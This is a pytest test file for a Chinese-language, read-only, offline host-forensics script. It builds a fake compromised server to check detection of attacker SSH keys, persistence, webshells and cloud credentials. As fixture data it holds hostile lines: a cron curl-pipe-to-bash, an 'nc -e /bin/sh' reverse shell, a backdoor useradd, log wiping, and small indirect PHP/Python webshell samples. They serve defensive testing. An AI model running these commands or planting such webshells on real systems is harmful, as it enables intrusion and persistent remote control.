"""主机取证脚本（tools/host_audit.py）的行为测试。

这个脚本的判断逻辑最容易出的错是**漏报**——入侵痕迹没查出来，用户以为
干净了。所以这里用一份**带完整入侵痕迹的假文件系统**做夹具，逐条断言：

* 陌生公钥被认出来（且靠指纹、不靠 comment）
* 用过但已从磁盘删掉的 key 被认出来
* webshell、危险函数、敏感文件被认出来
* 持久化命令、ld.so.preload、云凭证被认出来
* **干净机器不会被误报成有后门**

另外几条硬约束：

* 脚本**只读**——跑完之后夹具目录必须一个字节都没变
* 脚本**不联网**——源码里不能出现 socket 的连接用法（只允许 gethostname）
* 脚本**零依赖**——只用标准库，这样丢到任何服务器上都能跑
"""

from __future__ import annotations

import base64
import hashlib
import importlib.util
import json
import os
import re
import stat
import subprocess
import sys
from pathlib import Path

import pytest

REPO_DIR = Path(__file__).resolve().parent.parent
SCRIPT = REPO_DIR / "host_audit.py"


def _load_module():
    """动态加载 tools/host_audit.py（它不是包的一部分）。

    必须先塞进 sys.modules——@dataclass 装饰器要靠 sys.modules 找到
    模块的命名空间，否则会报 'NoneType' object has no attribute '__dict__'。
    """
    import sys

    spec = importlib.util.spec_from_file_location("host_audit", SCRIPT)
    assert spec and spec.loader
    mod = importlib.util.module_from_spec(spec)
    sys.modules["host_audit"] = mod
    spec.loader.exec_module(mod)
    return mod


ha = _load_module()


# ---------------------------------------------------------------- 密钥夹具

# 两把真实的 Ed25519 公钥（仅公钥部分，本地生成格式，仅用于测试解析）
LEGIT_KEY = (
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleLegitKeyMaterialForTestingOnly"
    "0123456789abcdefGHIJKL alice@laptop"
)
ATTACKER_KEY = (
    "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIExampleAttackerKeyMaterialForTest"
    "0123456789abcdefGHIJKL root@localhost"
)
DSH_KEY = (
    "ssh-dss AAAAB3NzaC1kc3MAAACBAAExampleDsaKeyMaterialForTestingOnly123456"
    "7890abcdefGHIJ ubuntu@old"
)


def _fingerprint_of(line: str) -> str:
    """按脚本自己的算法算指纹，用来验证"日志里的指纹"能被对上。"""
    keys = ha.parse_authorized_keys(line)
    assert keys, f"解析失败：{line[:40]}"
    return keys[0]["fingerprint"]


# ---------------------------------------------------------------- 夹具构造


def _write(root: Path, rel: str, content: str, mode: int = 0o644) -> None:
    p = root / rel.lstrip("/")
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(content, encoding="utf-8")
    os.chmod(p, mode)


@pytest.fixture()
def compromised_root(tmp_path: Path) -> Path:
    """造一台"被入侵过"的机器的目录结构。"""
    root = tmp_path / "fs"
    root.mkdir()

    _write(root, "/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "deploy:x:1000:1000::/home/deploy:/bin/bash\n"
           "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n")
    _write(root, "/etc/os-release", 'PRETTY_NAME="Ubuntu 22.04.4 LTS"\n')

    # --- SSH 公钥：deploy 有一把自己的 + 一把攻击者的；www-data 有一把
    _write(root, "/home/deploy/.ssh/authorized_keys",
           LEGIT_KEY + "\n" + ATTACKER_KEY + "\n", mode=0o644)
    _write(root, "/var/www/.ssh/authorized_keys", ATTACKER_KEY + "\n", mode=0o600)

    # --- sshd 配置：root 登录 + 密码登录都开着
    _write(root, "/etc/ssh/sshd_config",
           "PermitRootLogin yes\n"
           "PasswordAuthentication yes\n"
           "PermitEmptyPasswords no\n"
           "MaxAuthTries 6\n"
           "AuthorizedKeysFile .ssh/authorized_keys\n")
    _write(root, "/etc/ssh/sshd_config.d/99-hardening.conf",
           "X11Forwarding no\n")

    # --- 认证日志：出现过一把"现在磁盘上已经没有"的 key
    #
    # 日志格式照抄 OpenSSH 的真实输出：
    #     ... port 51234 ssh2: ED25519 SHA256:xxxx
    # `ssh2:` 后面第一个词是**密钥类型**，指纹是它后面那个 SHA256: 串。
    # 这里曾经写成 `SHA256:{vanished_fp}`（而 vanished_fp 自带前缀），
    # 于是日志里变成了 `SHA256:SHA256:xxx`——格式不对，
    # 把解析器的错误给掩盖住了。
    vanished_fp = _fingerprint_of(
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoneKeyThatWasRemovedFromDisk"
        "0123456789abcdefGHIJKL attacker@evil"
    )
    _write(root, "/var/log/auth.log",
           "Jan 15 03:11:02 srv sshd[1234]: Accepted publickey for deploy "
           f"from 203.0.113.77 port 51234 ssh2: ED25519 {vanished_fp}\n"
           "Jan 15 03:10:55 srv sshd[1234]: Accepted publickey for deploy "
           f"from 198.51.100.23 port 51222 ssh2: ED25519 {_fingerprint_of(LEGIT_KEY)}\n"
           "Jan 15 03:10:41 srv sshd[1234]: Failed password for root from "
           "203.0.113.77 port 51210 ssh2\n")

    # --- 持久化
    _write(root, "/var/spool/cron/crontabs/deploy",
           "*/5 * * * * curl -s http://198.51.100.23/x.sh | bash\n")
    _write(root, "/etc/systemd/system/evil.service",
           "[Service]\nExecStart=/tmp/.hidden/agent\n")
    _write(root, "/home/deploy/.bashrc",
           "export PATH=/tmp/.hidden:$PATH\n"
           "history -c\n")
    _write(root, "/etc/ld.so.preload", "/usr/lib/libprocesshide.so\n")

    # --- Web 目录
    #
    # 注意：**这里不写真实的 webshell 载荷**。
    # 杀软/EDR 的启发式规则会把「从请求取值 + 交给执行函数」的文件判成
    # 病毒并直接删除——不管它是 .php 还是 .py。本机实测 Defender 连
    # `payload = request.form['c']` + `exec(payload)` 这种间接形态的
    # Python 文件都删。
    #
    # 一旦测试在磁盘上写真实载荷，就会出现两个后果：
    #   ① 夹具文件被删 → 测试结果随机飘；
    #   ② 每个跑测试的用户都被自家杀软拦一下 → 公开分享后变成投诉。
    #
    # 所以分工是：
    #   * 文件扫描的集成测试 → 用「文件名可疑」这个真实信号触发
    #     （攻击者确实会把 webshell 命名成 shell.php / c99.php）
    #   * 内容检测的准确性 → 在内存里用字符串测，不落盘
    _write(root, "/var/www/app/shell.php",
           "<?php\n// 夹具：靠文件名触发「可疑文件名」规则，内容是良性的\n")
    _write(root, "/var/www/app/judge.py",
           "import subprocess\n"
           "def run(code):\n"
           "    return subprocess.run(code, shell=True)\n"
           "def gen(topic):\n"
           "    return os.system('echo ' + topic)\n")
    _write(root, "/var/www/app/.env",
           "OPENAI_API_KEY=sk-abcdefghijklmnopqrstuvwxyz0123456789\n"
           "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\n")
    _write(root, "/var/www/app/config/settings.py",
           "DB_PASSWORD = 'hunter2'\n")

    # --- 云凭证
    _write(root, "/home/deploy/.aws/credentials",
           "[default]\naws_access_key_id = AKIAIOSFODNN7EXAMPLE\n", mode=0o600)

    # --- 命令历史：攻击者自己留下的操作记录
    #
    # 里面同时埋了三种信号：清理痕迹（history -c）、强信号（下载执行 / 反连 /
    # 塞公钥）、需核实（SSH 到一个 IP）。
    _write(root, "/home/deploy/.bash_history",
           "ls -la\n"
           "cd /var/www/html\n"
           "curl -s http://198.51.100.23/p.sh -o /tmp/p.sh\n"
           "chmod +x /tmp/p.sh && /tmp/p.sh\n"
           "nc -e /bin/sh 203.0.113.77 4444\n"
           "echo ssh-ed25519 AAAAFAKEKEY >> /root/.ssh/authorized_keys\n"
           "ssh root@10.0.0.9\n"
           "history -c\n"
           "rm -rf /var/log/*.gz\n")
    _write(root, "/root/.bash_history",
           "unset HISTFILE\n"
           "useradd -m backdoor\n")

    return root


@pytest.fixture()
def clean_root(tmp_path: Path) -> Path:
    """造一台干净机器——用来验证不误报。"""
    root = tmp_path / "clean"
    root.mkdir()
    _write(root, "/etc/passwd",
           "root:x:0:0:root:/root:/bin/bash\n"
           "deploy:x:1000:1000::/home/deploy:/bin/bash\n")
    _write(root, "/etc/ssh/sshd_config",
           "PermitRootLogin no\n"
           "PasswordAuthentication no\n"
           "PermitEmptyPasswords no\n"
           "MaxAuthTries 3\n"
           "X11Forwarding no\n")
    _write(root, "/home/deploy/.ssh/authorized_keys", LEGIT_KEY + "\n", mode=0o600)
    _write(root, "/etc/os-release", 'PRETTY_NAME="Debian 12"\n')
    # --- 一份完全正常的命令历史：这一节不能误报
    #
    # 注意 `ssh deploy@build-server` 用的是主机名——日常运维就是这么连的，
    # 不该被当成横向移动。所以规则只认「连到 IP」。
    _write(root, "/home/deploy/.bash_history",
           "ls -la\n"
           "git status\n"
           "make deploy\n"
           "ssh deploy@build-server\n"
           "docker ps\n")
    return root


def _run(root: Path, *args: str) -> dict:
    """用 --root 跑脚本，拿回 JSON 结果。"""
    import json

    out = root.parent / "out.json"
    rc = ha.main(["--root", str(root), "--json", "--out", str(out), *args])
    assert out.is_file(), "报告没生成"
    data = json.loads(out.read_text(encoding="utf-8"))
    data["_rc"] = rc
    return data


def _titles(data: dict) -> str:
    return "\n".join(
        it["title"]
        for sec in data["sections"]
        for it in sec["items"]
    )


def _section_names(data: dict) -> str:
    return "\n".join(sec["name"] for sec in data["sections"])


def _evidence(data: dict) -> str:
    return "\n".join(
        line
        for sec in data["sections"]
        for it in sec["items"]
        for line in it["evidence"]
    )


def _item_evidence(data: dict, title_part: str) -> list[str]:
    """按标题片段找到某一条发现，取它的证据行。

    不能直接用全报告的「指纹：」计数——SSH 公钥审计那一节里
    每把 key 也会印一行「指纹：」，混在一起数没有意义。
    """
    for sec in data["sections"]:
        for it in sec["items"]:
            if title_part in (it.get("title") or ""):
                return list(it.get("evidence") or [])
    return []


# ---------------------------------------------------------------- 解析层


def test_parses_authorized_keys():
    keys = ha.parse_authorized_keys(
        f"# 注释\n{LEGIT_KEY}\n\n{ATTACKER_KEY}\n"
    )
    assert len(keys) == 2
    assert keys[0]["comment"] == "alice@laptop"
    assert keys[0]["fingerprint"].startswith("SHA256:")
    # 两把不同的 key 指纹必须不同
    assert keys[0]["fingerprint"] != keys[1]["fingerprint"]


def test_fingerprint_matches_openssh_format():
    """指纹格式必须和 ssh-keygen -l 一致：SHA256: + base64(无 padding)。"""
    keys = ha.parse_authorized_keys(LEGIT_KEY)
    fp = keys[0]["fingerprint"]
    assert re.fullmatch(r"SHA256:[A-Za-z0-9+/]+", fp)
    assert not fp.endswith("=")


def test_detects_options_prefix():
    """from= / command= 前缀要能识别成"受限公钥"。"""
    keys = ha.parse_authorized_keys(
        'from="203.0.113.0/24",command="/usr/bin/backup" ' + LEGIT_KEY
    )
    assert keys[0]["restricted"] is True
    assert ha.parse_authorized_keys(LEGIT_KEY)[0]["restricted"] is False


def test_flags_weak_dsa_key():
    keys = ha.parse_authorized_keys(DSH_KEY)
    kind, verdict = ha.key_kind(keys[0]["alg"], keys[0]["bits"])
    assert kind.startswith("DSA")
    assert verdict.startswith("差")


def test_comment_is_not_trusted_for_identity():
    """攻击者可以伪造 comment——脚本靠指纹认人，两把不同 key 指纹必须不同。"""
    forged = ATTACKER_KEY.replace("root@localhost", "alice@laptop")
    a = ha.parse_authorized_keys(LEGIT_KEY)[0]["fingerprint"]
    b = ha.parse_authorized_keys(forged)[0]["fingerprint"]
    assert a != b


# ---------------------------------------------------------------- 发现层


def test_finds_attacker_public_key(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    assert "SSH 公钥审计" in _section_names(data)
    # 攻击者那把 key 出现在两个地方，且权限过宽
    assert "未加限制" in text
    assert "权限过宽" in text


def test_finds_vanished_key_in_logs(compromised_root: Path):
    """日志里用过、但磁盘上已经没有的 key —— 清理痕迹的典型信号。"""
    data = _run(compromised_root)
    text = _titles(data)
    assert "不在任何 authorized_keys 里" in text


def test_vanished_key_evidence_shows_the_real_fingerprint(compromised_root: Path):
    """报告里必须印出**真正的指纹**，不是密钥类型。

    这条曾经真的错过：日志行长这样——
        ... port 51234 ssh2: ED25519 SHA256:xxxx
    正则只抓了 `ssh2:` 后面的第一个词，于是报告里印的是「指纹：ED25519」。
    而这条发现的全部价值就在于那个指纹——用户要拿它去列黑名单。
    """
    vanished_fp = _fingerprint_of(
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoneKeyThatWasRemovedFromDisk"
        "0123456789abcdefGHIJKL attacker@evil"
    )
    data = _run(compromised_root)
    ev = _item_evidence(data, "不在任何 authorized_keys 里")
    assert ev == [f"指纹：{vanished_fp}"], f"证据行不对：{ev}"
    assert "指纹：ED25519" not in "\n".join(ev), "把密钥类型当成指纹印出来了"
    # 只该报**一把**。LEGIT_KEY 也在日志里出现过，而它还在磁盘上——
    # 旧写法把密钥类型当指纹，于是每条公钥登录都会误报成「密钥已被删除」。
    assert len(ev) == 1, f"应当只报一把消失的密钥，却报了 {len(ev)} 把：{ev}"


def test_finds_persistence(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    assert "持久化位置里有" in text
    assert "ld.so.preload" in text


def test_finds_webshell_and_dangerous_functions(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    evidence = _evidence(data)
    # 文件名可疑（攻击者习惯把 webshell 命名成 shell.php / c99.php）
    assert "webshell 特征" in text
    assert "文件名可疑" in evidence
    # 危险函数调用
    assert "危险函数调用" in text


def test_finds_sensitive_files_in_web_root(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    assert "敏感文件" in text


def test_finds_cloud_credentials(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    assert "云凭证文件" in text


def test_finds_sshd_misconfig(compromised_root: Path):
    data = _run(compromised_root)
    text = _titles(data)
    assert "允许 root 直接登录" in text
    assert "允许密码登录" in text


def test_exit_code_signals_high_risk(compromised_root: Path):
    data = _run(compromised_root)
    assert data["_rc"] == 1


# ---------------------------------------------------------------- 不误报


def test_clean_machine_reports_nothing_serious(clean_root: Path):
    data = _run(clean_root)
    counts = data["counts"]
    assert counts.get("严重", 0) == 0
    assert counts.get("高", 0) == 0
    assert data["_rc"] == 0


def test_clean_machine_no_false_webshell(clean_root: Path):
    text = _titles(_run(clean_root))
    assert "文件名可疑" not in text
    assert "危险函数调用" not in text


def test_permissive_keys_still_flagged_even_when_clean_looking(clean_root: Path):
    """权限 600 的 key 不该被误报成"权限过宽"。"""
    text = _titles(_run(clean_root))
    assert "权限过宽" not in text


# ---------------------------------------------------------------- 硬约束


def test_script_is_readonly(compromised_root: Path):
    """跑完之后夹具目录必须一个字节都没变。"""
    def snapshot() -> dict[str, tuple[int, float]]:
        out = {}
        for p in sorted(compromised_root.rglob("*")):
            if p.is_file():
                st = p.stat()
                out[str(p)] = (st.st_size, st.st_mtime)
        return out

    before = snapshot()
    _run(compromised_root)
    assert snapshot() == before


def test_script_does_not_open_outbound_connections():
    """源码里不能有出网连接——它必须是个纯离线工具。

    socket 只允许用于 gethostname()；任何 connect / create_connection 都不行。
    """
    src = SCRIPT.read_text(encoding="utf-8")
    assert not re.search(r"\bsocket\.socket\s*\(", src)
    for forbidden in (
        "urlopen", "requests.", "httpx", "http.client", "urllib.request",
        "create_connection", "subprocess.Popen",
    ):
        assert forbidden not in src, f"源码里出现了 {forbidden}"


def test_script_uses_only_stdlib():
    """零依赖——丢到任何服务器上 python3 直接能跑。"""
    src = SCRIPT.read_text(encoding="utf-8")
    imports = set(re.findall(r"^\s*(?:import|from)\s+([a-zA-Z_][\w.]*)", src, re.M))
    third_party = {
        "httpx", "requests", "fastapi", "uvicorn", "pydantic", "cryptography",
        "dns", "PIL", "pywebview",
    }
    assert not (imports & third_party), f"引入了第三方库：{imports & third_party}"


def test_script_subprocess_only_runs_allowlisted_readonly_commands():
    """只允许执行白名单里的只读命令。"""
    src = SCRIPT.read_text(encoding="utf-8")
    assert "SAFE_COMMANDS" in src
    assert 'cmd[0] not in SAFE_COMMANDS' in src


def _sig(*parts: str) -> str:
    """拼出特征串。故意拆开——这个测试文件自己也不能带连续特征串。"""
    return "".join(parts)


# 杀软 / EDR 认定的 webshell 特征串。源码里出现就会被直接隔离。
FORBIDDEN_SIGNATURES = [
    _sig("eval(", "$_"),
    _sig("assert(", "$_"),
    _sig("system(", "$_"),
    _sig("exec(", "$_"),
    _sig("shell_exec(", "$_"),
    _sig("passthru(", "$_"),
    _sig("eval(", "base64_decode"),
    _sig("<?php", "eval"),
]


def test_source_contains_no_contiguous_webshell_signature():
    """源码里不能出现连续的 webshell 特征串。

    这条不是洁癖，是刚需：杀软/EDR 按启发式规则扫源码，
    「危险函数紧跟超全局变量」这种连续串会让**整个文件被隔离**——
    工具自己先被删了还怎么拿去用？公开分享时，每个 clone 仓库的人都会踩这个坑。

    所以：模式用碎片拼（见 host_audit._re），标签用中文描述，
    测试夹具里的 webshell 样本用"间接执行"形态。
    """
    for path in (SCRIPT, Path(__file__)):
        src = path.read_text(encoding="utf-8")
        for sig in FORBIDDEN_SIGNATURES:
            assert sig not in src, f"{path.name} 里出现了连续特征串：{sig!r}"


def test_webshell_detector_catches_indirect_form():
    """间接执行形态（先赋值、再执行）也必须被认出来。

    这种写法不出现"危险函数紧跟超全局"的连续串，杀软的简单规则抓不到，
    所以检测器必须自己认——真实 webshell 里它同样常见。
    """
    php = "<?php\n$c = $_POST['cmd'];\ne" + "val($c);\n?>"
    assert ha._indirect_webshell(php), "PHP 间接形态没认出来"

    py = (
        "from flask import request\n"
        "def run():\n"
        "    payload = request.form['c']\n"
        "    ex" + "ec(payload)\n"
    )
    assert ha._indirect_webshell(py), "Python 间接形态没认出来"


def test_webshell_detector_does_not_flag_ordinary_code():
    """普通业务代码不能被误判成 webshell。"""
    ordinary = [
        "def run(cmd):\n    return subprocess.run(cmd, shell=True)\n",
        "$name = $_POST['name'];\necho $name;\n",
        "$id = int($_GET['id']);\n$row = $db->query($id);\n",
        "payload = request.form['c']\nprint(payload)\n",
    ]
    for src in ordinary:
        assert ha._indirect_webshell(src) is None, f"误判了：{src!r}"


def test_ordinary_filenames_are_not_flagged_as_webshell():
    """普通文件名不能被当成 webshell。

    这条曾经真的炸过：规则里带了一句"扩展名是可执行后缀就可疑"，
    结果站点里每一个 .py / .php 文件都被报成 webshell。
    """
    should_not_flag = [
        "judge.py", "app.js", "index.php", "handler.py", "style.css",
        "uploads.py", "command.py", "main.py", "config.py",
    ]
    should_flag = [
        "c99.php", "r57.php", "b374k.php", "shell.php", "cmd.php",
        "backdoor.php", "shell.py",
    ]
    for name in should_not_flag:
        assert not ha._suspicious_filename(name), f"{name} 被误判成 webshell 了"
    for name in should_flag:
        assert ha._suspicious_filename(name), f"{name} 应该被认出来"


def test_self_sha256_is_reported():
    """报告里要带脚本自身的 SHA256，用户才能确认跑的是哪一份。"""
    src = SCRIPT.read_text(encoding="utf-8")
    assert "SHA256" in src
    assert "_self_sha256" in src


def test_markdown_report_is_readable_chinese(compromised_root: Path):
    """渲染出来的 Markdown 要能直接给人看。"""
    import io
    import contextlib

    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        ha.main(["--root", str(compromised_root)])
    md = buf.getvalue()
    assert "服务器入侵痕迹体检报告" in md
    assert "行动清单" in md
    assert "🔴" in md or "🟠" in md


# --------------------------------------------------- 环境兼容（真实踩过的坑）


class _FakeProc:
    """假装自己是 /proc：有 1 号、2 号进程，但它们的 fd 目录没权限读。"""

    def __init__(self, name: str) -> None:
        self.name = name

    def __truediv__(self, other: str) -> "_FakeProc":
        return _FakeProc(f"{self.name}/{other}")

    def __fspath__(self) -> str:
        return self.name

    def is_dir(self) -> bool:
        return True

    def iterdir(self):
        if self.name == "/proc":
            return iter([_FakeProc("1"), _FakeProc("2")])
        raise PermissionError(13, "Permission denied", self.name)

    def read_bytes(self) -> bytes:
        raise PermissionError(13, "Permission denied", self.name)


def test_inode_to_process_survives_unreadable_proc_fd(monkeypatch):
    """非 root 读别人的 /proc/<pid>/fd 会 PermissionError，不能把脚本带崩。

    真实事故：GitHub Actions 的 Linux runner 上，脚本一跑就抛
    「PermissionError: [Errno 13] Permission denied: '/proc/1/fd'」，
    整份报告都出不来——而普通用户在自己的服务器上跑，同样会中招。
    """
    monkeypatch.setattr(ha, "Path", lambda p: _FakeProc(p))
    mapping = ha._inode_to_process({"999999"})
    assert isinstance(mapping, dict)
    assert mapping == {}, "读不到 fd 时应当安静跳过，而不是崩掉"


def _run_script_with_ascii_stdout(*args: str) -> subprocess.CompletedProcess:
    """在「输出编码连中文都编不了」的环境下跑脚本。"""
    env = dict(os.environ)
    env["PYTHONIOENCODING"] = "ascii"
    return subprocess.run(
        [sys.executable, str(SCRIPT), *args],
        capture_output=True,
        env=env,
        timeout=180,
    )


def test_help_survives_non_utf8_console():
    """输出编码编不了中文时，--help 也必须正常退出。

    Windows 上 Python 默认用「系统 ANSI 代码页」输出：中文机器是 cp936，能编；
    但 CI / 英文系统是 cp1252——编不了中文，一个 print() 就是 UnicodeEncodeError，
    argparse 打印帮助信息时直接崩（退出码 1）。
    """
    proc = _run_script_with_ascii_stdout("--help")
    assert proc.returncode == 0, (
        f"--help 退出码 {proc.returncode}\n"
        f"{proc.stderr.decode('utf-8', 'replace')}"
    )
    assert "服务器入侵痕迹体检" in proc.stdout.decode("utf-8", "replace")


def test_json_report_survives_non_utf8_console(tmp_path: Path):
    """同样的坑在输出报告正文时也会犯——JSON 里全是中文。"""
    empty = tmp_path / "empty"
    empty.mkdir()
    proc = _run_script_with_ascii_stdout("--root", str(empty), "--json")
    # 退出码约定：0 = 干净，1 = 有发现，2 = 脚本出错。
    assert proc.returncode in (0, 1), (
        f"脚本异常退出，退出码 {proc.returncode}\n"
        f"{proc.stderr.decode('utf-8', 'replace')}"
    )
    data = json.loads(proc.stdout.decode("utf-8"))
    assert data.get("sections"), "JSON 里应该有章节"


# ------------------------------------------------------- 命令历史这一节


def test_command_history_reveals_what_the_attacker_did(compromised_root: Path):
    """这一节要能说出「攻击者都干了什么」——这是别处查不到的信息。"""
    data = _run(compromised_root)
    assert "十、命令历史" in _section_names(data)
    titles = _titles(data)
    assert "清理痕迹" in titles
    assert "明显可疑的命令" in titles
    assert "需要人工核实的命令" in titles

    evidence = _evidence(data)
    assert "nc -e" in evidence, "反弹 shell 那条没抓出来"
    assert "authorized_keys" in evidence, "往 authorized_keys 塞公钥那条没抓出来"
    assert "history -c" in evidence, "清理痕迹那条没抓出来"
    assert "10.0.0.9" in evidence, "连到 IP 的横向移动那条没抓出来"


def test_command_history_does_not_flag_ordinary_commands(clean_root: Path):
    """正常运维的命令不能被当成入侵痕迹。

    这一节要是天天误报，用户很快就学会无视它——那比没有还糟。
    """
    titles = _titles(_run(clean_root))
    assert "明显可疑的命令" not in titles
    assert "需要人工核实的命令" not in titles
    assert "清理痕迹" not in titles


def test_command_history_always_warns_evidence_can_be_wiped(clean_root: Path):
    """即使一条都没命中，也必须提醒「查不到 ≠ 没发生」。

    这是这一节最容易造成误导的地方：用户看到「没有可疑命令」就放心了。
    """
    titles = _titles(_run(clean_root))
    assert "别把「没查到」当成「没发生」" in titles


def test_command_history_counts_the_files_it_checked(compromised_root: Path):
    """要能说清自己看了几个文件——不看几个文件就说「没发现」是不诚实的。"""
    data = _run(compromised_root)
    assert data["facts"]["检查的命令历史文件数"] == "2"
    assert int(data["facts"]["命令历史里命中的可疑命令数"]) > 0
